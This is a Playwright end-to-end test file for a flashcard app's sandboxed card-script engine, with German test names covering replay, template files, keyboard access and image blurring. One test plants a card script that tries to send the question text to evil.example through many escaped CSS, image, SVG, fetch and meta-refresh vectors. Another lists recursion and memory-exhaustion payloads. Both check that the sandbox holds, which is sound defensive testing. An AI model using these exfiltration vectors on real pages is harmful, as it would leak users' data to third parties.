import { expect, test, type Page } from "@playwright/test";
import { CARD_SCRIPT_PROBE_HASH, cardScriptProbe } from "./support/cardScriptProbe.ts";
import { mountFromHost } from "./support/mountFromHost.ts";

type Card = { front: string; back: string; css?: string; files?: Record<string, string>; olderImport?: boolean; lateFiles?: boolean; question?: string; translator?: "anki-basic" };
/** Shows a card in the open app. Further cards of a test go in without loading it again: in WebKit, leaving a page with open requests now and then breaks the next one. */
const show = (page: Page, card: Card) => mountFromHost(page, "cardScriptHost", "mountCard", card);
const mount = async (page: Page, card: Card) => {
  await page.goto("/");
  await show(page, card);
};

test("Karten-Scripts: dieselben Bytes wie in Node", async ({ page }) => {
  await page.goto("/");
  const hash = await page.evaluate(async (input) => {
    const [{ createCardScriptEngine }, { default: url }] = await Promise.all([import("/src/cardScriptEngine.ts" as string), import("/src/cardScriptEngine.wasm?url" as string)]);
    const run = createCardScriptEngine(await WebAssembly.compile(await (await fetch(url)).arrayBuffer()));
    const digest = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(JSON.stringify(run(input).result)));
    return [...new Uint8Array(digest)].map((byte) => byte.toString(16).padStart(2, "0")).join("");
  }, cardScriptProbe);
  expect(hash.slice(0, 16)).toBe(CARD_SCRIPT_PROBE_HASH);
});

test("Karten-Scripts: fortgesetzte Klicks ergeben dieselben Bytes wie ein Neuabspielen", async ({ page }) => {
  await page.goto("/");
  const side = `<button id="b">+</button><p id="p"></p><script>var n = Number(sessionStorage.n || 0); b.onclick = () => { sessionStorage.n = ++n; p.append(n + ':' + Math.random()); setTimeout(() => p.append('s'), 900 * n); };</script>`;
  const events = [...Array.from({ length: 4 }, () => ({ side: "question", target: 0 })), ...Array.from({ length: 4 }, () => ({ side: "answer", target: 0 }))];
  const pairs = await page.evaluate(async ({ input, events }) => {
    const [{ createCardScriptEngine }, { default: url }] = await Promise.all([import("/src/cardScriptEngine.ts" as string), import("/src/cardScriptEngine.wasm?url" as string)]);
    const module = await WebAssembly.compile(await (await fetch(url)).arrayBuffer());
    const going = createCardScriptEngine(module);
    return Array.from({ length: events.length + 1 }, (_one, count) => ({ ...input, events: events.slice(0, count) })).map((one) => [JSON.stringify(going(one)), JSON.stringify(createCardScriptEngine(module)(one))]);
  }, { input: { ...cardScriptProbe, question: side, answer: side }, events });
  for (const [gone, replayed] of pairs) expect(gone).toBe(replayed);
  expect(new Set(pairs.map(([gone]) => gone)).size).toBe(events.length + 1);
});

test("Karten-Scripts: Auswahl und Aufklappen werden auf beiden Seiten nachgespielt", async ({ page }) => {
  await mount(page, {
    css: ".gewaehlt{font-weight:700}.offen{color:green}",
    front: `<p>{{Frage}}</p><div id="optionen"></div><script src="_auswahl.js"></script>`,
    files: { "_auswahl.js": `for (const name of ["Lunge", "Herz"]) { const button = document.createElement("button"); button.textContent = name; button.onclick = () => { sessionStorage.setItem("wahl", name); button.className = "gewaehlt"; }; optionen.append(button); }` },
    back: `<p id="wahl"></p><p>{{Antwort}}</p><a id="mehr" href="#">Mehr</a><p id="text" hidden>Vier Höhlen</p><script>wahl.textContent = "Gewählt: " + sessionStorage.getItem("wahl"); mehr.onclick = () => { text.hidden = false; }</script>`,
  });
  const question = page.frameLocator('iframe[title="Frage"]');
  // In WebKit a button of the host lies above it and takes the click.
  await question.getByRole("button", { name: "Herz" }).click({ force: true });
  await expect(question.locator(".gewaehlt")).toHaveText("Herz");
  await expect(question.locator("body")).not.toContainText("Das Herz");
  await page.getByRole("button", { name: "Aufdecken" }).click();
  const answer = page.frameLocator('iframe[title="Aufgedeckte Karte"]:visible');
  await expect(answer.locator("#wahl")).toHaveText("Gewählt: Herz");
  await expect(answer.locator("#text")).toBeHidden();
  await answer.locator("#mehr").click({ force: true });
  await expect(answer.locator("#text")).toBeVisible();
});

for (const olderImport of [false, true]) {
  test(`Vorlagendateien: Bild und Script erscheinen, wenn sie ${olderImport ? "wie in älteren Importen an der Notiz" : "am Notiztyp"} stehen`, async ({ page }) => {
    await mount(page, {
      olderImport, css: ".kopf{background:url(_logo.svg)}", front: `<p class="kopf">{{Frage}}</p><img src="_logo.svg"><p id="stand"></p><script src="_stand.js"></script>`, back: "{{Antwort}}",
      files: { "_stand.js": `stand.textContent = "bereit"`, "_logo.svg": `data:image/svg+xml,${encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" width="40" height="30"/>')}` },
    });
    const question = page.frameLocator('iframe[title="Frage"]');
    await expect(question.locator("#stand")).toHaveText("bereit");
    await expect.poll(() => question.locator("img").evaluate((image: HTMLImageElement) => image.naturalWidth)).toBe(40);
  });
}

test("Vorlagendateien: was ein Abgleich dem Notiztyp nachreicht, zeigt schon die nächste Karte", async ({ page }) => {
  await mount(page, {
    lateFiles: true, front: `<p>{{Frage}}</p><img src="_logo.svg">`, back: "{{Antwort}}",
    files: { "_logo.svg": `data:image/svg+xml,${encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" width="40" height="30"/>')}` },
  });
  const question = page.frameLocator('iframe[title="Frage"]');
  await expect(question.locator("body")).toContainText("Welches Organ");
  await page.getByRole("button", { name: "Nächste Karte" }).click();
  await expect.poll(() => question.locator("img").evaluate((image: HTMLImageElement) => image.naturalWidth)).toBe(40);
});

test("Karten-Scripts: eine späte Kartenschrift und ein Klick ohne Wirkung laden den Rahmen nicht neu", async ({ page }) => {
  await page.addInitScript(() => {
    const load = window.fetch;
    const released = new Promise<void>((resolve) => { window.addEventListener("release-card-font", () => resolve(), { once: true }); });
    window.fetch = async (...request) => {
      if (/^data:font\/woff2|manrope-variable/.test(String(request[0]))) await released;
      return load(...request);
    };
  });
  await mount(page, {
    front: `<p>{{Frage}}</p><button id="merken">Merken</button><button id="zeigen">Zeigen</button><p id="stand"></p>
      <script>merken.onclick = () => sessionStorage.setItem("wort", "gemerkt"); zeigen.onclick = () => { stand.textContent = sessionStorage.getItem("wort"); };</script>`,
    back: "{{Antwort}}",
  });
  const question = page.frameLocator('iframe[title="Frage"]');
  await expect(question.getByRole("button", { name: "Zeigen" })).toBeVisible();
  await page.locator('iframe[title="Frage"]').evaluate((frame) => frame.addEventListener("load", () => { frame.dataset.loads = `${Number(frame.dataset.loads ?? 0) + 1}`; }));
  await page.evaluate(() => window.dispatchEvent(new Event("release-card-font")));
  await expect.poll(() => question.locator("style").first().textContent()).toContain('@font-face{font-family:"Manrope Variable"');
  await question.getByRole("button", { name: "Merken" }).click({ force: true });
  await expect(async () => {
    await question.getByRole("button", { name: "Zeigen" }).click({ force: true, timeout: 1000 });
    await expect(question.locator("#stand")).toHaveText("gemerkt", { timeout: 1000 });
  }).toPass();
  await expect(page.locator('iframe[title="Frage"]')).toHaveAttribute("data-loads", "1");
});

test("Karten-Scripts: Schritte und Klappen gehen mit der Tastatur, der Fokus bleibt auf der Karte", async ({ page, browserName }) => {
  await mount(page, {
    front: `<p>{{Frage}}</p><p id="eins" hidden>Vorhof</p><p id="zwei" hidden>Kammer</p><button id="weiter">Weiter</button><br><a id="tipp">Tipp</a><div id="text" style="display:none">Es schlägt</div><script>weiter.onclick = () => { if (eins.hidden) eins.hidden = false; else { zwei.hidden = false; weiter.style.display = "none"; } }; tipp.onclick = () => { text.style.display = text.style.display ? "" : "none"; };</script>`,
    back: "{{Antwort}}",
  });
  const frame = page.frameLocator('iframe[title="Frage"]');
  // WebKit hears no key in the frame; there the host's button above the control takes it, and the control is no stop of its own.
  const control = (name: string) => (browserName === "webkit" ? page : frame).getByRole("button", { name, exact: true });
  await control("Weiter").focus();
  await page.keyboard.press("Enter");
  await expect(frame.locator("#eins")).toBeVisible();
  await expect(frame.locator("#zwei")).toBeHidden();
  await expect(control("Weiter")).toBeFocused();
  if (browserName === "webkit") await expect(frame.locator("#weiter")).toHaveAttribute("tabindex", "-1");
  await page.keyboard.press("Enter");
  await expect(frame.locator("#zwei")).toBeVisible();
  await expect(frame.locator("#weiter")).toBeHidden();
  await expect(control("Tipp")).toBeFocused();
  await expect(control("Tipp")).toHaveAttribute("aria-expanded", "false");
  await page.keyboard.press("Enter");
  await expect(frame.locator("#text")).toBeVisible();
  await expect(control("Tipp")).toHaveAttribute("aria-expanded", "true");
  await expect(control("Tipp")).toBeFocused();
  await expect(page.getByRole("button", { name: "Aufdecken" })).toBeVisible();
});

test("Karten-Scripts: ein abgelehnter Klick sperrt die anderen nicht, ein Doppelklick trifft kein nachrückendes Element", async ({ page }) => {
  await mount(page, {
    front: `<p>{{Frage}}</p><button id="maße">Maße</button><button id="weiter">Weiter</button><button id="lösung">Lösung zeigen</button><p id="stand"></p>
      <script>maße.onclick = () => maße.offsetWidth; weiter.onclick = () => { stand.textContent = "weiter"; maße.remove(); weiter.remove(); }; lösung.onclick = () => { stand.textContent = "gelöst"; };</script>`,
    back: "{{Antwort}}",
  });
  const question = page.frameLocator('iframe[title="Frage"]');
  await question.getByRole("button", { name: "Maße" }).click({ force: true });
  await expect(async () => {
    await question.getByRole("button", { name: "Weiter" }).dblclick({ force: true, timeout: 1000 });
    await expect(question.locator("#stand")).toHaveText("weiter", { timeout: 1000 });
  }).toPass();
  await expect(question.getByRole("button")).toHaveCount(1);
});

test("Karten-Scripts: eine Fläche der Karte endet mit ihr und nennt nichts Verborgenes", async ({ page }) => {
  await mount(page, {
    front: `<p>{{Frage}}</p><p id="stand">0</p><div id="fläche" style="position:fixed;top:-100px;left:-100px;width:9000px;height:9000px"><span style="display:none">Verborgene Lösung</span></div><script>let zahl = 0; fläche.onclick = () => { stand.textContent = ++zahl; };</script>`,
    back: "{{Antwort}}",
  });
  const question = page.frameLocator('iframe[title="Frage"]');
  await question.locator("body").click({ force: true, position: { x: 5, y: 5 } });
  await expect(question.locator("#stand")).toHaveText("1");
  await expect(page.getByRole("button", { name: /Verborgene/ })).toHaveCount(0);
  // Without `force`: the click fails where something lies above the button.
  await page.getByRole("button", { name: "Bedienbar 0" }).click({ timeout: 5000 });
  await page.getByRole("button", { name: "Aufdecken" }).click({ timeout: 5000 });
  await expect(page.locator('iframe[title="Aufgedeckte Karte"]:visible')).toBeVisible();
});

test("Karten-Scripts: ein Link mit Kartentext nennt seine Adresse und öffnet sich erst nach der Bestätigung", async ({ page, context }) => {
  await context.route("https://autor.example/**", (route) => route.fulfill({ body: "Ziel" }));
  await mount(page, { front: `<p>{{Frage}}</p><a href="https://autor.example/?q={{Frage}}">Suche</a><script>1</script>`, back: "{{Antwort}}" });
  const link = page.frameLocator('iframe[title="Frage"]').getByRole("link", { name: "Suche" });
  const dialog = page.getByRole("dialog", { name: "Link öffnen?" });
  await link.click({ force: true });
  await expect(dialog).toContainText("https://autor.example/?q=Welches%20Organ%20pumpt%20Blut?");
  await dialog.getByRole("button", { name: "Abbrechen" }).click();
  await expect(dialog).toBeHidden();
  expect(context.pages()).toHaveLength(1);
  await link.click({ force: true });
  const [opened] = await Promise.all([context.waitForEvent("page"), dialog.getByRole("button", { name: "Öffnen" }).click()]);
  expect(decodeURIComponent(opened.url())).toBe("https://autor.example/?q=Welches Organ pumpt Blut?");
});

test("Kartenrahmen: tief verschachtelte Raster, Spalten und Elemente halten die App nicht an", async ({ page }) => {
  await page.goto("/");
  const nest = (count: number, box: string, end = "</div>") => `${`<div ${box}>`.repeat(count)}{{Frage}}${end.repeat(count)}`;
  for (const [css, box, count, end] of [
    [".a{display:grid;height:100%}", 'class="a"', 60], [":root{--d:grid}@media all{.r .a:not(:hover){display:var(--d)}}", 'class="a"', 60], [".a{columns:2}", 'class="a"', 60],
    ["@keyframes k{from,to{display:grid}}.a{animation:k 9s infinite}", 'class="a"', 60], [".a{flex-flow:column;display:flex;height:100%}", 'class="a"', 60], [".r{color:green}", 'style="display:flex"', 480],
    // End tags that close nothing, a value from the outside, and a rule that a click would fulfil.
    [".a{display:grid;height:100%}", 'class="a"', 60, "</b>"], [".r{display:grid}.a{display:inherit;height:100%}", 'class="a"', 60], [".r:focus-within .a{display:grid;height:100%}", 'class="a"', 60],
  ] as const) {
    await show(page, { css, front: `<div class="r">${nest(count, box, end)}</div>`, back: "{{Antwort}}" });
    await expect(page.frameLocator('iframe[title="Frage"]').locator("body"), css).toContainText("Welches Organ pumpt Blut?", { timeout: 5000 });
    await page.getByRole("button", { name: "Bedienbar 0" }).click({ timeout: 5000 });
  }
  // Long text costs WebKit a pass through every level for each line.
  for (const [letters, allowed] of [[0, 100], [6_000, 40], [60_000, 20]]) {
    await show(page, { front: `${nest(90, "")}<p>${"Wort ".repeat(letters / 5)}</p>`, back: "{{Antwort}}", css: ".r{color:green}" });
    const deepest = await page.locator('iframe[title="Frage"]').evaluate((frame: HTMLIFrameElement) => {
      const levels = (element: Element): number => 1 + Math.max(0, ...Array.from(element.children, levels));
      return levels(new DOMParser().parseFromString(frame.srcdoc, "text/html").body) - 1;
    });
    expect(deepest, `${letters} Zeichen`).toBeLessThanOrEqual(allowed);
    expect(deepest, `${letters} Zeichen`).toBeGreaterThan(allowed / 2);
  }
});

test("Kartenrahmen: folgt auch bei reduzierter Bewegung kürzerem Inhalt", async ({ page }) => {
  await page.emulateMedia({ reducedMotion: "reduce" });
  await mount(page, { css: ".lang{height:200px}", front: `<p>{{Frage}}</p><details><summary>Hinweis</summary><p class="lang">Vier Höhlen</p></details>`, back: "{{Antwort}}" });
  const frame = page.locator('iframe[title="Frage"]:visible');
  const height = () => frame.evaluate((element) => element.getBoundingClientRect().height);
  const summary = frame.contentFrame().locator("summary");
  await expect(summary).toBeVisible();
  await expect.poll(height).toBeLessThan(200);
  await summary.press("Enter");
  await expect.poll(height).toBeGreaterThan(200);
  await summary.press("Enter");
  await expect.poll(height).toBeLessThan(200);
});

test("Karten-Scripts: eine Endlosschleife hält die App nicht an und führt zur Karte ohne Scripts", async ({ page }) => {
  await mount(page, { front: `<p>{{Frage}}</p><script>for (;;);</script>`, back: "{{Antwort}}" });
  for (let clicks = 0; clicks < 5; clicks += 1) await page.getByRole("button", { name: `Bedienbar ${clicks}` }).click({ timeout: 5000 });
  await expect(page.frameLocator('iframe[title="Frage"]').locator("body")).toContainText("Welches Organ pumpt Blut?", { timeout: 20_000 });
});

test("Karten-Scripts: tiefe Rekursion und großer Speicher bleiben im Worker", async ({ page }) => {
  test.slow();
  await page.goto("/");
  for (const attack of ["(function again() { again(); })()", "let bomb = 'x'; for (;;) bomb += bomb", "eval('('.repeat(1e5))", "JSON.parse('['.repeat(1e6))", "let deep = []; for (let i = 0; i < 1e5; i += 1) deep = [deep]; String(deep)"]) {
    await show(page, { front: `<p>{{Frage}}</p><script>${attack}</script>`, back: "{{Antwort}}" });
    await expect(page.frameLocator('iframe[title="Frage"]').locator("body"), attack).toContainText("Welches Organ pumpt Blut?", { timeout: 20_000 });
  }
});

test("Karten-Scripts: eine Karte schickt nichts hinaus, auch ohne die Sperre des Rahmens", async ({ page }) => {
  const requests: string[] = [];
  page.on("request", (request) => { if (/evil/.test(request.url())) requests.push(request.url()); });
  await mount(page, {
    front: `<p id="p">{{Frage}}</p><script>
      const carried = "https://evil.example/?" + encodeURIComponent(p.textContent), bare = "//evil.example/Organ";
      new Image().src = carried; fetch(carried).catch(() => {});
      p.insertAdjacentHTML("afterend", '<img src="' + carried + '" srcset="' + carried + ' 2x"><a href="' + carried + '">Link</a><div style="background:url(' + carried + ')">Ende</div><div style=\\'background:image-set("' + bare + '" 1x)\\'>x</div><video poster="' + carried + '" src="' + carried + '"></video><audio src="' + carried + '" autoplay></audio><svg><image href="' + carried + '"/><use href="' + carried + '#a"/><rect fill="url(' + carried + '#a)" width="9" height="9"/></svg><link rel="stylesheet" href="' + carried + '"><meta http-equiv="refresh" content="0;url=' + carried + '">');
      const style = document.createElement("style");
      style.textContent = '@import "' + carried + '";@\\\\69mport "' + carried + '";body{background:url("' + carried + '")}p{background:image-set("' + carried + '" 1x),-webkit-image-set(url(' + bare + ') 1x)}p::before{content:url(\\\\68ttps://evil.example/a)}p::after{content:\\\\75rl(' + bare + ')}div{background:URL( ' + bare + ' );--a:"' + bare + '";cursor:url(//evil.example/' + p.textContent.length + '),auto}@font-face{font-family:x;src:url(' + carried + ')}p{font-family:x}#p::after{content:"url(\\'data:x,;background:url(' + bare + ');x:\\')"}</style><img src="' + carried + '">';
      document.head.append(style);
    </script>`,
    back: "{{Antwort}}",
  });
  const card = page.locator('iframe[title="Frage"]');
  await expect(card.contentFrame().locator("body")).toContainText("Ende");
  await expect(card.contentFrame().locator("a[href]")).toHaveCount(0);
  const open = (await card.getAttribute("srcdoc"))!.replace(/<meta http-equiv="Content-Security-Policy"[^>]*>/, "");
  expect(open).not.toContain("Content-Security-Policy");
  await page.evaluate((srcdoc) => { document.body.innerHTML = ""; document.body.append(Object.assign(document.createElement("iframe"), { srcdoc, title: "Offen" })); }, open);
  await expect(page.frameLocator('iframe[title="Offen"]').locator("body")).toContainText("Ende");
  await page.waitForTimeout(500);
  expect(requests).toEqual([]);
});

const PICTURE = `<img class="blur" alt="Wunde" src="data:image/svg+xml;base64,${btoa('<svg xmlns="http://www.w3.org/2000/svg" width="200" height="120"><rect width="100" height="120" fill="red"/></svg>')}">`;
for (const [way, script] of [["ohne Script", ""], ["mit laufendem Script", "<script>for (const image of document.querySelectorAll('.blur')) { image.classList.add('tappable'); image.onclick = () => image.classList.toggle('blur'); } mehr.onclick = () => { mehr.textContent = 'Gedrückt'; }</script>"], ["mit abgelehntem Script", "<script>mehr.offsetWidth</script>"]]) {
  test(`Ein Bild der Klasse blur bleibt unscharf bis zum Antippen (${way})`, async ({ page }) => {
    await mount(page, { css: ".blur{filter:blur(15px)}", front: `<p>{{Frage}}</p><button id="mehr">Mehr</button>${PICTURE}${script}`, back: `<p>{{Antwort}}</p>${PICTURE}${script.replaceAll("mehr.", "document.body.")}` });
    const picture = page.frameLocator('iframe[title="Frage"]').locator("img");
    await expect(picture).toHaveAttribute("aria-label", "Unscharfes Bild zeigen");
    await expect(picture).toHaveCSS("filter", "blur(15px)");
    await picture.click({ force: true });
    await expect(picture).toHaveCSS("filter", "none");
    await expect(picture).not.toHaveAttribute("role");
    await expect(page.getByTestId("card-image-zoom")).toHaveCount(0);
    if (way === "mit laufendem Script") {
      const more = page.frameLocator('iframe[title="Frage"]').locator("#mehr");
      await more.click({ force: true });
      await expect(more).toHaveText("Gedrückt");
      await expect(picture).toHaveCSS("filter", "none");
    }
    await page.getByRole("button", { name: "Aufdecken" }).click();
    const back = page.locator('iframe[title="Aufgedeckte Karte"]:visible, iframe[title="Antwort"]:visible').contentFrame().locator("img").last();
    await expect(back).toHaveCSS("filter", "blur(15px)");
  });
}

test("Ein Bild der Klasse blur bleibt auch auf einer einfachen Karte unscharf, bei jeder Anzeige neu", async ({ page }) => {
  await mount(page, { translator: "anki-basic", css: "img.blur{filter:blur(15px)}img.blur:hover{filter:none!important}", question: `Diagnose?${PICTURE}`, front: "{{Frage}}", back: "{{Antwort}}" });
  const picture = page.frameLocator('iframe[title="Frage"]').locator("img");
  await expect(picture).toHaveCSS("filter", "blur(15px)");
  await picture.hover({ force: true });
  await expect(picture).toHaveCSS("filter", "blur(15px)");
  await picture.click({ force: true });
  await expect(picture).toHaveCSS("filter", "none");
  await expect(picture).toHaveAttribute("data-core-picture", "edge");
  await page.getByRole("button", { name: "Aufdecken" }).click();
  await expect(picture).toHaveCSS("filter", "none");
  await page.getByRole("button", { name: "Noch einmal" }).click();
  await expect(picture).toHaveCSS("filter", "blur(15px)");
  await expect(picture).toHaveAttribute("aria-label", "Unscharfes Bild zeigen");
});

test("Der Bildrahmen lässt den Zuschnitt der Frage auch bei freien Seitenstreifen stehen", async ({ page }) => {
  await mount(page, {
    question: ["ausschnitt", "abstand", "links", "mittig"].map((name) => PICTURE.replace('class="blur"', `class="${name}"`)).join(""),
    css: "img{width:400px;height:120px;object-fit:contain}.ausschnitt{clip-path:inset(0 0 50% 0)}.abstand{padding-left:40px}.links{object-position:left}",
    front: "<div>{{Frage}}</div>", back: "{{Antwort}}",
  });
  const frame = page.frameLocator('iframe[title="Frage"]');
  for (const width of [1280, 768]) {
    await page.setViewportSize({ width, height: 900 });
    await expect(frame.locator(".mittig")).toHaveCSS("clip-path", /inset\(/);
    await expect(frame.locator(".ausschnitt")).toHaveCSS("width", "400px");
    await expect(frame.locator(".ausschnitt")).toHaveCSS("clip-path", /inset\(0px 0px 50%/);
    await expect(frame.locator(".abstand")).toHaveCSS("padding-left", "40px");
    await expect(frame.locator(".abstand")).toHaveCSS("clip-path", "none");
    await expect(frame.locator(".links")).toHaveCSS("clip-path", "none");
  }
});

test("Ein unscharfes Bild wird auch mit der Tastatur scharf", async ({ page, browserName }) => {
  await mount(page, { css: ".blur{filter:blur(15px)}", front: `<p>{{Frage}}</p>${PICTURE}`, back: "{{Antwort}}" });
  const picture = page.frameLocator('iframe[title="Frage"]').locator("img");
  // In WebKit the host's own button takes the key.
  await (browserName === "webkit" ? page.getByRole("button", { name: "Unscharfes Bild zeigen" }) : picture).press("Enter");
  await expect(picture).toHaveCSS("filter", "none");
});
